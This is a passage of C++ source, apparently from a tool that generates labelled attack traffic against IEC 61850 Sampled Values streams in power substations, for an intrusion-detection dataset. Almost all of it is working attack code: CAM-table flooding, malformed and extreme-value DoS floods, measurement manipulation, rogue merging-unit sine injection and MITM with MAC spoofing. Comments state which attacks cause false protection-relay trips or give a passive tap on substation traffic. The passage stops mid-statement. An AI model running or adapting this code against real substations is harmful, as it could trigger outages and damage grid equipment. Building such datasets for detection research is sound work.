bool send_raw_frame(pcap_t* handle, const uint8_t* data, size_t len, CsvLogger* logger,  CsvRow& row) {
    row.forwardTime = current_timestamp_float();
    // 1. Force the logger to save the packet FIRST
    if (logger) {
        logger->log_frame(row);
    }

    // 2. NOW try to send it to the interface
    if (pcap_sendpacket(handle, data, static_cast<int>(len)) != 0) {
        // It's okay if this fails now, the CSV is already saved!
        return false; 
    }
    
    return true;
}

// Build a minimal raw Ethernet frame for CAM table exhaustion.
// Content is irrelevant — the attack effect is purely from the random source MAC
// causing the switch to learn a new table entry for every frame sent.
// We use 60-byte padding (minimum Ethernet frame size) to maximise frames-per-second.
// EtherType 0x0800 (IPv4) is used so the frame looks plausible to a switch but does
// NOT need to contain any valid SV PDU — that would waste bytes and slow the attack.
std::vector<uint8_t> build_cam_flood_frame(const std::string& dst_mac) {
    std::vector<uint8_t> frame;
    // Destination: broadcast or the substation SV multicast — anything gets the switch
    // to store the (random_src_mac → ingress_port) CAM entry.
    auto dst = mac_from_string(dst_mac);
    auto src = random_mac();   // fresh random src MAC per frame
    frame.insert(frame.end(), dst.begin(), dst.end());
    frame.insert(frame.end(), src.begin(), src.end());
    // EtherType 0x0800 (IPv4) — plausible, not SV
    frame.push_back(0x08); frame.push_back(0x00);
    // Payload: zeroes to reach minimum Ethernet frame size (60 bytes before FCS)
    frame.resize(60, 0x00);
    return frame;
}

std::vector<uint8_t> build_malformed_frame(const Config& cfg) {
    std::vector<uint8_t> apdu;
    apdu.push_back(static_cast<uint8_t>(rand_int(0, 255)));
    for (int i = 0, n = rand_int(8, 96); i < n; ++i) apdu.push_back(static_cast<uint8_t>(rand_int(0, 255)));
    std::vector<uint8_t> frame;
    auto dst = mac_from_string(cfg.dst_mac);
    auto src = mac_from_string(cfg.src_mac);
    frame.insert(frame.end(), dst.begin(), dst.end());
    frame.insert(frame.end(), src.begin(), src.end());
    write_u16(frame, VLAN_ETHERTYPE);
    write_u16(frame, 4 << 13);
    write_u16(frame, SV_ETHERTYPE);
    write_u16(frame, cfg.app_id);
    write_u16(frame, static_cast<uint16_t>(8 + apdu.size()));
    write_u16(frame, 0);
    write_u16(frame, 0);
    frame.insert(frame.end(), apdu.begin(), apdu.end());
    while (frame.size() < 60) frame.push_back(0);
    return frame;
}

void run_generator_attack(const Config& cfg, pcap_t* forward_handle, CsvLogger* logger) {
    auto start = std::chrono::high_resolution_clock::now();
    uint64_t sent = 0;
    int smp_cnt = cfg.smp_cnt;
    std::cout << "[attack] " << scenario_name(cfg.scenario) << " generator" << std::endl;

    auto make_gen_row = [&](const std::string& atk, const std::vector<float>& vals, int smpcnt) {
        CsvRow r;
        r.source = cfg.src_mac;  r.destination = cfg.dst_mac;
        r.type = "0x88ba";  r.appId = std::to_string(cfg.app_id);
        r.length = "N/A";  r.svID = cfg.sv_id;  r.datSet = cfg.dat_set;
        r.smpCnt = std::to_string(smpcnt);  r.confRev = "1";
        r.refrTm = timestamp_to_string(current_timestamp_float());
        r.smpSynch = "2";  r.smpRate = std::to_string(cfg.smp_rate);
        for (size_t i = 0; i < r.channels.size(); ++i)
            r.channels[i] = i < vals.size() ? float_to_string(vals[i]) : "0.000";
        r.attack = atk;
        return r;
    };

    if (cfg.scenario == Scenario::DENIAL_OF_SERVICE) {
        std::string mode = random_choice(std::vector<std::string>{
            "malformed_flood",       // tiny malformed SV frames — parser CPU exhaustion
            "valid_sv_flood",        // well-formed valid SV at maximum rate — subscriber overload
            "zero_value_flood",      // all measurements forced to zero — zero-power blindness
            "extreme_value_flood",   // very large measurement values — false fault / relay saturation
            // "channel_knockout"       // all channels = 0 to simulate CT/VT failure
        });
        std::cout << "[attack] denial of service (" << mode << ")" << std::endl;
        while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::high_resolution_clock::now() - start).count() < cfg.duration) {
            int burst = rand_int(3, 20);
            for (int i = 0; i < burst; ++i) {
                std::vector<uint8_t> frame;
                std::vector<float> log_vals(8, 0.0f);
                if (mode == "malformed_flood") {
                    frame = build_malformed_frame(cfg);
                } else if (mode == "zero_value_flood" || mode == "channel_knockout") {
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id, smp_cnt,
                                                  std::vector<float>(8, 0.0f),
                                                  SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    smp_cnt = (smp_cnt + 1) % SV_WRAP_DEFAULT;
                } else if (mode == "extreme_value_flood") {
                    log_vals = std::vector<float>(8, 99999.0f);
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id, smp_cnt,
                                                  log_vals, SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    smp_cnt = (smp_cnt + 1) % SV_WRAP_DEFAULT;
                } else {
                    // valid_sv_flood
                    float value = random_choice(std::vector<float>{100.0f, 141.4f, 99999.0f});
                    log_vals = std::vector<float>(8, value);
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id, smp_cnt,
                                                  log_vals, SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    smp_cnt = (smp_cnt + 1) % SV_WRAP_DEFAULT;
                }
                if (send_frame(forward_handle, frame, logger,
                               make_gen_row(scenario_name(cfg.scenario), log_vals, smp_cnt))) ++sent;
                // No sleep: tight loop is the point — exhaust the receiver's fixed-size hardware buffer
            }
            // Yield briefly between bursts to avoid starving the OS; target 8000+ pps
            std::this_thread::sleep_for(std::chrono::microseconds(50));
        }
    } else if (cfg.scenario == Scenario::MAC_ARP_FLOODING) { // sending only generated frames not normal SV frames recieving from publisher
        // CAM table exhaustion: flood the switch with frames from randomised source MACs.
        // The switch stores one CAM entry per unique (src_mac, port) pair.
        // Once the table is full (typically 8k-64k entries) it enters fail-open (hub) mode:
        // all frames are broadcast to every port, giving the attacker a passive tap on all
        // substation traffic without needing physical access to the mirror port.
        //
        // Key difference from DoS/packet_flooding:
        //   - DoS      → exhausts the IED application (parser / relay logic)
        //   - flooding → exhausts the switch hardware CAM table (Layer 2 plane)
        //   - mac_arp  → exhausts the switch CAM table via random source MACs
        //
        // Frame content is irrelevant — no SV PDU is needed.  Using a 60-byte minimal
        // Ethernet frame maximises the number of frames the NIC can push per second.
        std::cout << "[attack] MAC/CAM table exhaustion — random src MAC flood" << std::endl;
        while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::high_resolution_clock::now() - start).count() < cfg.duration) {
            auto frame = build_cam_flood_frame(cfg.dst_mac);
            CsvRow r;
            // Record the random src MAC that was actually used (embedded in bytes 6-11)
            r.source      = mac_to_string(frame.data() + 6);
            r.destination = cfg.dst_mac;
            r.type        = "0x0800";  // IPv4 placeholder — not an SV frame
            r.appId       = "N/A"; r.length = std::to_string(frame.size());
            r.svID = "N/A"; r.datSet = "N/A";
            r.smpCnt = "N/A"; r.confRev = "N/A";
            r.refrTm = timestamp_to_string(current_timestamp_float());
            r.smpSynch = "N/A"; r.smpRate = "N/A";
            for (auto& ch : r.channels) ch = "0.000";
            r.attack = scenario_name(cfg.scenario);
            if (send_frame(forward_handle, frame, logger, r)) ++sent;
            // No sleep: tight loop — CAM exhaustion requires sustained high pps
        }
    }
    std::cout << scenario_name(cfg.scenario) << " complete: sent=" << sent << std::endl;
}

pcap_t* open_capture_handle(const std::string& iface, char* errbuf) {
    pcap_t* handle = pcap_create(iface.c_str(), errbuf);
    if (!handle) return nullptr;

    pcap_set_snaplen(handle, 65535);
    pcap_set_promisc(handle, 1);
    pcap_set_immediate_mode(handle, 1);
    pcap_set_timeout(handle, 1);
    pcap_set_buffer_size(handle, PCAP_CAPTURE_BUFFER_SIZE);

    int activate_result = pcap_activate(handle);
    if (activate_result < 0) {
        snprintf(errbuf, PCAP_ERRBUF_SIZE, "%s", pcap_geterr(handle));
        pcap_close(handle);
        return nullptr;
    }

    bpf_program filter{};
    if (pcap_compile(handle, &filter, SV_BPF_FILTER, 1, PCAP_NETMASK_UNKNOWN) == -1) {
        snprintf(errbuf, PCAP_ERRBUF_SIZE, "%s", pcap_geterr(handle));
        pcap_close(handle);
        return nullptr;
    }
    if (pcap_setfilter(handle, &filter) == -1) {
        snprintf(errbuf, PCAP_ERRBUF_SIZE, "%s", pcap_geterr(handle));
        pcap_freecode(&filter);
        pcap_close(handle);
        return nullptr;
    }
    pcap_freecode(&filter);
    return handle;
}

void forward_packets(const Config& cfg) {
    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* forward_handle = pcap_open_live(cfg.forward_iface.c_str(), 65535, 1, 1, errbuf);
    if (!forward_handle) {
        std::cerr << "[error] failed to open forward device: " << errbuf << std::endl;
        return;
    }
    std::cout << "[attack] forward opened on interface: " << cfg.forward_iface << std::endl;

    std::unique_ptr<CsvLogger> logger;
    if (cfg.enable_csv) logger = std::make_unique<CsvLogger>(cfg.csv_path, cfg.csv_queue_size);

    pcap_t* capture_handle = open_capture_handle(cfg.capture_iface, errbuf);
    if (!capture_handle) {
        std::cerr << "[error] failed to open capture device: " << errbuf << std::endl;
        pcap_close(forward_handle);
        return;
    }
    std::cout << "[attack] capture opened on interface: " << cfg.capture_iface << std::endl;

    uint64_t captured = 0, forwarded = 0, dropped = 0, parse_errors = 0;
    auto start = std::chrono::high_resolution_clock::now();
    auto last_status = start;
    AttackScheduler scheduler(cfg, start);

    // ── Per-scenario sub-mode lists for ModeScheduler ────────────────────────
    // These mirror the mode sets used in dataset_generator.py and the attack
    // implementation branches below.  Order is deterministic (declaration order);
    // the outer dataset orchestrator shuffles if needed.
    static const std::vector<std::string> DM_MODES = {
        "scale", "offset", "zero", "negate", "noise", "force_max",
        "fault_simulation", "step", "ramp", "fake_sine",
        "phase_shift", "harmonic_injection", "phase_swap_ab", "phase_swap_ac"
    };
    static const std::vector<std::string> DOS_MODES = {
        /*"malformed_flood"*/ "valid_sv_flood", "zero_value_flood", "extreme_value_flood"
    };
    static const std::vector<std::string> REPLAY_MODES = {
        "cycle", /*"newest", "oldest", "random"*/
    };
    static const std::vector<std::string> SEQ_MODES = {
        "rollback", "jump", "zero", "random"
    };
    static const std::vector<std::string> DELAY_MODES = {
        "fixed"
    };

    // Choose the mode list for this scenario
    const std::vector<std::string>* cycle_modes_ptr = nullptr;
    switch (cfg.scenario) {
        case Scenario::DATA_MANIPULATION:
        case Scenario::MAN_IN_THE_MIDDLE:  cycle_modes_ptr = &DM_MODES;     break;
        case Scenario::DENIAL_OF_SERVICE:  cycle_modes_ptr = &DOS_MODES;    break;
        case Scenario::REPLAY:             cycle_modes_ptr = &REPLAY_MODES; break;
        case Scenario::SEQUENCE_MANIPULATION: cycle_modes_ptr = &SEQ_MODES; break;
        case Scenario::DELAY:              cycle_modes_ptr = &DELAY_MODES;  break;
        default: break;
    }
    static const std::vector<std::string> EMPTY_MODES;
    ModeScheduler mode_scheduler(cfg, cycle_modes_ptr ? *cycle_modes_ptr : EMPTY_MODES);

    if (cfg.mode_cycle && cycle_modes_ptr && !cycle_modes_ptr->empty()) {
        int    n     = static_cast<int>(cycle_modes_ptr->size());
        double slot  = cfg.mode_gap_sec + cfg.mode_window_sec;
        double total = slot * n + cfg.mode_gap_sec;
        std::cout << "[mode-cycle] ENABLED for " << scenario_name(cfg.scenario)
                  << " — " << n << " modes × "
                  << cfg.mode_window_sec << "s + " << cfg.mode_gap_sec << "s gap"
                  << " = " << total << "s total cycle" << std::endl;
        std::cout << "[mode-cycle] flat timeline: warmup " << cfg.attack_start_sec
                  << "s → [gap→MODE[0]→gap→MODE[1]→...→MODE[" << (n-1) << "]→gap]"
                  << " (no outer window cycling)" << std::endl;
        std::cout << "[mode-cycle] order: ";
        for (size_t i = 0; i < cycle_modes_ptr->size(); ++i) {
            if (i) std::cout << " → ";
            std::cout << (*cycle_modes_ptr)[i];
        }
        std::cout << std::endl;
    } else if (cfg.mode_cycle) {
        std::cout << "[mode-cycle] ENABLED but scenario '"
                  << scenario_name(cfg.scenario)
                  << "' has no sub-modes — runs as continuous single attack after warmup." << std::endl;
    }
    std::deque<std::vector<uint8_t>> replay_buffer;
    // Frozen snapshot taken at the moment the attack window opens.
    // We replay FROM this snapshot so the receiver sees genuinely old frames loop.
    std::vector<std::vector<uint8_t>> replay_snapshot;
    size_t  replay_cursor          = 0;
    bool    replay_snapshot_taken  = false;
    std::deque<std::pair<std::chrono::high_resolution_clock::time_point, std::vector<uint8_t>>> delay_queue;

    std::string dm_current_mutation_mode = cfg.mutation_mode.empty()
        ? random_data_manipulation_mode()
        : cfg.mutation_mode;
    // When mode_cycle=true these get overwritten per-tick by mode_scheduler.update()
    std::string mitm_mode = cfg.mutation_mode.empty()
        ? random_choice(std::vector<std::string>{"scale", "offset", "negate", "noise", "phase_shift"})
        : cfg.mutation_mode;
    std::string suppression_mode = random_choice(std::vector<std::string>{/*"probabilistic", "every_nth",*/ "burst"});
    int msg_suppress_drop_remaining = rand_int(5, 10);
    bool msg_suppress_mark_next = true;
    int msg_suppress_forward_remaining = 0;
    std::string sequence_mode = cfg.mutation_mode.empty()
        ? random_choice(std::vector<std::string>{"rollback", "jump", "zero", "random"})
        : cfg.mutation_mode;
    std::string replay_mode = cfg.replay_mode.empty() ? "cycle" : cfg.replay_mode;
    std::string delay_mode = cfg.delay_mode.empty()
        ? random_choice(std::vector<std::string>{"fixed"})
        : cfg.delay_mode;
    std::string dos_mode = cfg.mutation_mode.empty()
        ? random_choice(std::vector<std::string>{/*"malformed_flood",*/ "valid_sv_flood",
                                                  "zero_value_flood", "extreme_value_flood"})
        : cfg.mutation_mode;
    std::string inject_mode = random_choice(std::vector<std::string>{"low", "high", "toggle"});
    int synthetic_smp_cnt = cfg.smp_cnt;
    int tamper_rate = rand_int(25, 65);
    int drop_percent = rand_int(10, 90);
    int nth_frame = 3;   // drop every 3rd sample — relay interpolation handles 1-2 but not 1-in-3
    int burst_drop = rand_int(10, 20);   // 10-20 consecutive drops per methodology
    int burst_pass = rand_int(20, 80);   // legitimate samples between burst drops
    int delay_ms = rand_int(20, 200); // 2-5 seconds of delay for delay attack
    int replay_depth = rand_int(200, 500);  // ~50–200 samples of steady-state to buffer before replaying
    int flood_pps = rand_int(4000, 8000);
    bool toggle = false;
    // std::optional<std::array<uint8_t, 6>> spoof_mac = rand_int(0, 99) < 25 ? std::optional<std::array<uint8_t, 6>>(random_mac()) : std::nullopt;
    std::optional<std::array<uint8_t, 6>> spoof_mac = std::optional<std::array<uint8_t, 6>>(random_mac()) ;
    g_ramp_value = 0.0f;  // reset ramp state for a fresh attack session
    double phase_shift_rad = cfg.phase_shift_deg * M_PI / 180.0;

    int    dm_attack_packet_counter = 0;
    std::vector<size_t> dm_affected_channels = random_channel_subset();

    std::cout << "[attack] starting scenario '" << scenario_name(cfg.scenario) << "'" << std::endl;
    std::cout << "[scheduler] normal for " << cfg.attack_start_sec
              << "s, attack for " << cfg.attack_duration_sec
              << "s, normal gap " << cfg.normal_gap_sec << "s" << std::endl;

    while (std::chrono::duration_cast<std::chrono::seconds>(std::chrono::high_resolution_clock::now() - start).count() < cfg.duration) {
        struct pcap_pkthdr* pkt_header = nullptr;
        const uint8_t* pkt_data = nullptr;
        int res = pcap_next_ex(capture_handle, &pkt_header, &pkt_data);
        if (res <= 0 || !pkt_header || !pkt_data || pkt_header->caplen == 0) continue;
        if (!is_sv_packet(pkt_data, pkt_header->caplen)) continue;
        ++captured;

        

        L2Fields fields;
        bool parsed = parse_l2_fields(pkt_data, pkt_header->caplen, fields,true);
        if (!parsed) {
            ++parse_errors;
            continue;
        }
        if (fields.app_id != TARGET_SV_APP_ID) {
            ++dropped;
            continue;
        }

        std::vector<std::vector<uint8_t>> out_frames;
        bool drop_original = false;
        const std::vector<float>* csv_row_samples = &fields.apdu.samples;
        std::vector<float> mutated_samples_for_csv;
        std::string attack = scenario_name(cfg.scenario);
        auto packet_now = std::chrono::high_resolution_clock::now();

        // ── Timing authority ─────────────────────────────────────────────────
        // mode_cycle=true  → ModeScheduler is the sole authority.
        //                    AttackScheduler is still called for elapsed_sec but its
        //                    active/changed fields are ignored.
        // mode_cycle=false → AttackScheduler is the sole authority (original behaviour).
        bool attack_active = false;

        if (cfg.mode_cycle) {
            // ── MODE-CYCLE PATH ───────────────────────────────────────────────
            double session_elapsed = std::chrono::duration<double>(packet_now - start).count();
            ModeState ms = mode_scheduler.update(session_elapsed);

            if (ms.changed) {
                if (!ms.active && !ms.in_gap && ms.all_done) {
                    std::cout << "[mode-cycle] t=" << std::fixed << std::setprecision(2)
                              << session_elapsed << "s  ALL MODES COMPLETE" << std::endl;
                } else if (ms.in_gap) {
                    std::cout << "[mode-cycle] t=" << std::fixed << std::setprecision(2)
                              << session_elapsed << "s  GAP [" << ms.mode_index << "] (normal)" << std::endl;
                } else if (ms.active) {
                    std::cout << "[mode-cycle] t=" << std::fixed << std::setprecision(2)
                              << session_elapsed << "s  MODE[" << ms.mode_index << "] = "
                              << (ms.mode.empty() ? "(single)" : ms.mode) << std::endl;
                    // Apply the new mode to each scenario's runtime variable
                    if (cfg.scenario == Scenario::DATA_MANIPULATION ||
                        cfg.scenario == Scenario::MAN_IN_THE_MIDDLE) {
                        dm_current_mutation_mode = ms.mode.empty() ? dm_current_mutation_mode : ms.mode;
                        mitm_mode                = dm_current_mutation_mode;
                        dm_attack_packet_counter = 0;
                        dm_affected_channels     = random_channel_subset();
                        if (dm_current_mutation_mode == "ramp") g_ramp_value = 0.0f;
                        std::cout << "[mode-cycle] dm/mitm mode=" << dm_current_mutation_mode
                                  << " fields=" << channel_subset_string(dm_affected_channels) << std::endl;
                    } else if (cfg.scenario == Scenario::DENIAL_OF_SERVICE) {
                        if (!ms.mode.empty()) dos_mode = ms.mode;
                        std::cout << "[mode-cycle] dos mode=" << dos_mode << std::endl;
                    } else if (cfg.scenario == Scenario::REPLAY) {
                        if (!ms.mode.empty()) replay_mode = ms.mode;
                        replay_snapshot.clear(); replay_snapshot_taken = false; replay_cursor = 0;
                        std::cout << "[mode-cycle] replay mode=" << replay_mode << std::endl;
                    } else if (cfg.scenario == Scenario::SEQUENCE_MANIPULATION) {
                        if (!ms.mode.empty()) sequence_mode = ms.mode;
                        std::cout << "[mode-cycle] seq mode=" << sequence_mode << std::endl;
                    } else if (cfg.scenario == Scenario::DELAY) {
                        if (!ms.mode.empty()) delay_mode = ms.mode;
                        delay_queue.clear();
                        std::cout << "[mode-cycle] delay mode=" << delay_mode << std::endl;
                    }
                } else {
                    // warmup
                    std::cout << "[mode-cycle] t=" << std::fixed << std::setprecision(2)
                              << session_elapsed << "s  NORMAL warmup" << std::endl;
                }
            }

            // MAC_ARP and DOS are always-on generator attacks — active any time after warmup and not in gap
            if (cfg.scenario == Scenario::MAC_ARP_FLOODING ||
                cfg.scenario == Scenario::DENIAL_OF_SERVICE) {
                attack_active = (session_elapsed >= cfg.attack_start_sec) && !ms.in_gap && !ms.all_done;
            } else {
                attack_active = ms.active;
            }

        } else {
            // ── ORIGINAL SCHEDULER PATH ───────────────────────────────────────
            AttackWindow window = scheduler.update(packet_now);

            if (cfg.scenario == Scenario::MAC_ARP_FLOODING ||
                cfg.scenario == Scenario::DENIAL_OF_SERVICE) {
                attack_active = true;
            } else {
                attack_active = window.active;
            }

            if (window.changed) {
                std::cout << "[scheduler] t=" << std::fixed << std::setprecision(2)
                          << window.elapsed_sec << "s -> "
                          << (window.active ? "ATTACK" : "NORMAL")
                          << " (" << scenario_name(cfg.scenario) << ")" << std::endl;

                if (window.active && cfg.scenario == Scenario::DATA_MANIPULATION) {
                    dm_attack_packet_counter = 0;
                    dm_affected_channels = random_channel_subset();
                    dm_current_mutation_mode = cfg.mutation_mode.empty()
                        ? random_data_manipulation_mode()
                        : cfg.mutation_mode;
                    if (dm_current_mutation_mode == "ramp") g_ramp_value = 0.0f;
                    std::cout << "[dm] mode=" << dm_current_mutation_mode
                              << ", fields=" << channel_subset_string(dm_affected_channels) << "\n";
                }

                if (!window.active) {
                    if (cfg.scenario == Scenario::REPLAY) {
                        replay_snapshot.clear(); replay_snapshot_taken = false; replay_cursor = 0;
                    } else if (cfg.scenario == Scenario::DELAY) {
                        delay_queue.clear();
                    }
                }
            }
        }

        if (!attack_active || cfg.scenario == Scenario::NONE || cfg.scenario == Scenario::EAVESDROPPING) {
            attack = "normal";
            if (cfg.scenario == Scenario::REPLAY) {
                replay_buffer.push_back(fields.frame);
                if (replay_buffer.size() > static_cast<size_t>(replay_depth))
                    replay_buffer.pop_front();
            }
            out_frames.push_back(fields.frame);
        } else if (cfg.scenario == Scenario::DATA_MANIPULATION) {
            // Phase-based sequential state machine:
            //   NORMAL  phase: forward packets unmodified, label = "normal"
            //   ATTACK  phase: manipulate current/voltage fields, label = "data_manipulation"
            // Transitions: after normal_window packets → switch to attack,
            //              after attack_window packets → switch back to normal.  Repeat.
            if (false) {
                // ── NORMAL PHASE ─────────────────────────────────────────────────────────
                attack = "normal";
                // csv_row_samples already points to fields.apdu.samples (original values)
                out_frames.push_back(fields.frame);
                ++dm_attack_packet_counter;
            } else {
                // ── ATTACK PHASE ─────────────────────────────────────────────────────────
                // drop_original = true so only the manipulated frame goes to the wire
                drop_original = true;
                int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000;

                // 1. Get the real decoded samples (always present after parse_l2_fields)
                auto base_samples = samples_from_fields(fields);

                // 2. Apply mutation
                std::vector<float> mutated_all;
                if (dm_current_mutation_mode == "phase_swap_ab") {
                    mutated_all = base_samples;
                    swap_phases(mutated_all, 0, 1);   // Ia ↔ Ib
                    swap_phases(mutated_all, 4, 5);   // Va ↔ Vb
                } else if (dm_current_mutation_mode == "phase_swap_ac") {
                    mutated_all = base_samples;
                    swap_phases(mutated_all, 0, 2);   // Ia ↔ Ic
                    swap_phases(mutated_all, 4, 6);   // Va ↔ Vc
                } else {
                    mutated_all = mutate_samples(base_samples, dm_current_mutation_mode,
                                             /*scale=*/rand_real(1.5, 3.0),
                                             /*current_offset=*/rand_real(50.0, 100.0),
                                             /*voltage_offset=*/rand_real(-1000.0, 1000.0),
                                             cfg.freq_hz,
                                             fields.apdu.smpCnt, smp_rate_val,
                                             phase_shift_rad, cfg.harmonic_frac);
                }

                std::vector<float> mutated = apply_selected_channels(base_samples, mutated_all, dm_affected_channels);

                // 3. Try fast in-place patch first (avoids full frame rebuild overhead)
                auto frame = fields.frame;
                bool patched = patch_samples(frame, fields, mutated);

                if (!patched) {
                    // seqData_offset not found or frame too small — do a full rebuild
                    // This guarantees the mutated values always reach the wire
                    L2Fields mod_fields = fields;
                    if (!cfg.svid_spoof.empty()) mod_fields.apdu.svID = cfg.svid_spoof;
                    frame = build_l2_frame_from_fields(mod_fields, mutated, mod_fields.apdu.smpCnt);
                }

                // Point csv_row_samples at the mutated values so the CSV records what was sent
                mutated_samples_for_csv = mutated;
                csv_row_samples = &mutated_samples_for_csv;

                // Diagnostic: print before/after for first 5 attack packets to confirm mutation
                if (dm_attack_packet_counter < 5) {
                    std::cout << "[dm] pkt#" << dm_attack_packet_counter
                              << " mode=" << dm_current_mutation_mode
                              << " fields=" << channel_subset_string(dm_affected_channels)
                              << " seqOff=" << fields.apdu.seqData_offset
                              << " seqLen=" << fields.apdu.seqData_len
                              << " patched=" << (patched ? "yes" : "REBUILT")
                              << "\n       Ia: " << (base_samples.size() > 0 ? base_samples[0] : 0)
                              << " -> " << (mutated.size() > 0 ? mutated[0] : 0)
                              << "  Ib: " << (base_samples.size() > 1 ? base_samples[1] : 0)
                              << " -> " << (mutated.size() > 1 ? mutated[1] : 0)
                              << "  Va: " << (base_samples.size() > 4 ? base_samples[4] : 0)
                              << " -> " << (mutated.size() > 4 ? mutated[4] : 0)
                              << std::endl;
                }

                out_frames.push_back(std::move(frame));
                ++dm_attack_packet_counter;
            }
        } else if (cfg.scenario == Scenario::DENIAL_OF_SERVICE) {
            // Application-layer DoS: exhaust the IED's SV parser, relay protection logic,
            // or subscriber receive buffer with malformed / extreme-value frames.
            //
            // Key difference from mac_arp and packet_flooding:
            //   - mac_arp      → targets the SWITCH CAM table (L2 plane, random src MACs)
            //   - pkt_flooding → amplifies a VALID SV stream to overflow IED SV buffer
            //   - dos          → sends INVALID or extreme-value SV frames to crash/saturate
            //                    the IED application (ASN.1 parser, relay algorithm)
            //
            // DoS must NOT be throttled by the incoming SV capture rate.  A real DoS
            // attacker does not wait for a legitimate frame to arrive — it blasts frames
            // at wire speed continuously.  We implement this by sending a tight burst
            // immediately on each capture-loop tick AND dropping the original SV frame
            // so the legitimate stream does not mask the attack packets.
            drop_original = true;
            int burst = rand_int(3, 20);
            for (int i = 0; i < burst; ++i) {
                std::vector<uint8_t> frame;
                std::vector<float> vals(8, 0.0f);
                if (dos_mode == "malformed_flood") {
                    // Random garbage bytes with a valid SV EtherType header — forces the
                    // IED's ASN.1 / BER decoder to fail at maximum rate.
                    frame = build_malformed_frame(cfg);
                } else if (dos_mode == "zero_value_flood") {
                    // All 8 channels = 0.0 A / 0.0 V — simulates total CT/VT failure,
                    // causing protection relays to issue false "loss of voltage" trips.
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id,
                                                  synthetic_smp_cnt, vals,
                                                  SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    synthetic_smp_cnt = (synthetic_smp_cnt + 1) % SV_WRAP_DEFAULT;
                } else if (dos_mode == "extreme_value_flood") {
                    // Saturate all channels at ±99999 — triggers relay threshold trips
                    // and may cause fixed-point overflow in older relay DSPs.
                    vals.assign(8, 99999.0f);
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id,
                                                  synthetic_smp_cnt, vals,
                                                  SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    synthetic_smp_cnt = (synthetic_smp_cnt + 1) % SV_WRAP_DEFAULT;
                } else {
                    // valid_sv_flood: well-formed frames at 3-20× normal rate.
                    // The IED subscriber drops packets that arrive faster than smpRate
                    // allows, but the sheer volume stalls its receive thread.
                    float value = random_choice(std::vector<float>{100.0f, 141.4f, 99999.0f});
                    vals.assign(8, value);
                    frame = build_synthetic_frame(cfg.src_mac, cfg.dst_mac, cfg.app_id,
                                                  synthetic_smp_cnt, vals,
                                                  SV_ETHERTYPE, cfg.sv_id, cfg.dat_set, cfg.smp_rate);
                    synthetic_smp_cnt = (synthetic_smp_cnt + 1) % SV_WRAP_DEFAULT;
                }
                out_frames.push_back(std::move(frame));
            }
        } else if (cfg.scenario == Scenario::MAC_ARP_FLOODING) {
            // CAM table exhaustion does NOT operate per captured SV packet.
            // We intercept capture to detect when we are live, but the actual attack
            // runs a tight burst of minimal Ethernet frames (random src MACs) on each
            // captured packet tick.  The captured SV frame is dropped; the burst of
            // CAM-flood frames are injected instead.
            // Typical CAM table: 8k-64k entries.  At 10k frames/s this fills in ~1-6 s.
            drop_original = true;
            int cam_burst = rand_int(5, 20);  // inject this many CAM entries per tick
            for (int i = 0; i < cam_burst; ++i) {
                out_frames.push_back(build_cam_flood_frame(cfg.dst_mac));
            }
        } else if (cfg.scenario == Scenario::FALSE_INJECTION) {
            // Drop the real stream — rogue Merging Unit replaces it entirely
            drop_original = true;
            // Synthesise a proper 50 Hz sine wave sample at the current smpCnt position
            // smpRate from parsed frame (default 4000 sps if unknown)
            int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 80;
            // std::cout << "smpRate="<< fields.apdu.smpRate<< std::endl;
            double freq_hz = 50.0;  // grid frequency
            double angle = 2.0 * 3.14159265358979323846 * (fields.apdu.smpCnt % smp_rate_val) / smp_rate_val;
            // std::cout << "smpCnt=" << fields.apdu.smpCnt<< " angle=" << angle * 180.0 / M_PI<< std::endl;
            // Peak amplitudes: currents ~141 A (100 A RMS), voltages ~155563 V (110 kV RMS)
            float i_peak = 141.4f;
            float v_peak = 155563.0f;
            std::vector<float> sine_samples = {
                static_cast<float>(i_peak * std::sin(angle)),                       // Ia
                static_cast<float>(i_peak * std::sin(angle - 2.0943951023931953)),  // Ib  (-120°)
                static_cast<float>(i_peak * std::sin(angle + 2.0943951023931953)),  // Ic  (+120°)
                0.0f,                                                                 // In (neutral)
                static_cast<float>(v_peak * std::sin(angle)),                       // Va
                static_cast<float>(v_peak * std::sin(angle - 2.0943951023931953)),  // Vb
                static_cast<float>(v_peak * std::sin(angle + 2.0943951023931953)),  // Vc
                0.0f                                                                  // Vn
            };
            auto frame = fields.frame;
            bool patched = patch_samples(frame, fields, sine_samples);
            if (!patch_smp_synch(frame, fields, 1)) {
                patched = false;
            }

            if (!patched) {
                frame = build_l2_frame_from_fields(fields, sine_samples,
                                                   fields.apdu.smpCnt, std::nullopt,
                                                   /*smpSynch=*/1);
            }

            out_frames.push_back(std::move(frame));
        } else if (cfg.scenario == Scenario::MAN_IN_THE_MIDDLE) {
            // Scale currents/voltages or shift to create artificial imbalance that triggers
            // differential protection (87L/87B). Scale factor 0.7-1.3 is enough to look
            // like an internal fault to most IEDs.
            double mitm_scale = rand_real(0.7, 1.3);
            double current_offset = rand_real(-50.0, 50.0);
            double voltage_offset = rand_real(-1000.0, 1000.0);
            // std::cout<< "MITM mode=" << mitm_mode<< " scale=" << mitm_scale<< " offset=" << current_offset<< std::endl;
            auto samples = mutate_samples(samples_from_fields(fields), mitm_mode, mitm_scale, current_offset, voltage_offset);
            // std::cout<< "Ia "<< fields.apdu.samples[0]<< " -> "<< samples[0]<< std::endl;
            auto frame = fields.frame;
            if (spoof_mac && frame.size() >= 12) std::copy(spoof_mac->begin(), spoof_mac->end(), frame.begin() + 6);
            if (patch_samples(frame, fields, samples)) {
                out_frames.push_back(std::move(frame));
            } else {
